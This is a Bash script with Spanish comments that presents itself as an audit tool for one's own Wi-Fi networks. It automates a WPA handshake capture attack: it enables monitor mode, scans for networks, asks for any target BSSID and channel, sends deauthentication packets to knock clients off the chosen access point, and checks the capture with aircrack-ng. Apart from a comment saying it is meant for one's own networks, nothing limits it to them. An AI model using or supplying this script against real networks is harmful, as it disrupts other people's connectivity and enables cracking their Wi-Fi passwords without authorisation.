#!/bin/bash

# wifi_audit.sh - Para auditoría de redes propias
# Uso: sudo ./wifi_audit.sh

if [ "$EUID" -ne 0 ]; then 
    echo "Ejecutar como root: sudo $0"
    exit 1
fi

INTERFACE="wlan0"
MONITOR_IFACE="${INTERFACE}mon"

# Instalar dependencias si no existen
apt-get update && apt-get install -y aircrack-ng hashcat hcxdumptool

echo "[*] Iniciando modo monitor en $INTERFACE..."
airmon-ng check kill
airmon-ng start $INTERFACE

echo "[*] Escaneando redes disponibles (Ctrl+C para detener)..."
timeout 30 airodump-ng $MONITOR_IFACE --write /tmp/scan_results

echo "[*] Introduce el BSSID del objetivo:"
read TARGET_BSSID
echo "[*] Introduce el canal (CH):"
read CHANNEL

echo "[*] Iniciando captura de handshake..."
mkdir -p /tmp/handshake_capture
airodump-ng -c $CHANNEL --bssid $TARGET_BSSID -w /tmp/handshake_capture/capture $MONITOR_IFACE &
AIRODUMP_PID=$!

sleep 5

echo "[*] Enviando paquetes de desautenticación..."
aireplay-ng -0 10 -a $TARGET_BSSID $MONITOR_IFACE

wait $AIRODUMP_PID

echo "[*] Captura guardada en /tmp/handshake_capture/"
echo "[*] Verificando handshake capturado..."
aircrack-ng /tmp/handshake_capture/capture-01.cap

# Detener modo monitor
airmon-ng stop $MONITOR_IFACE
service NetworkManager restart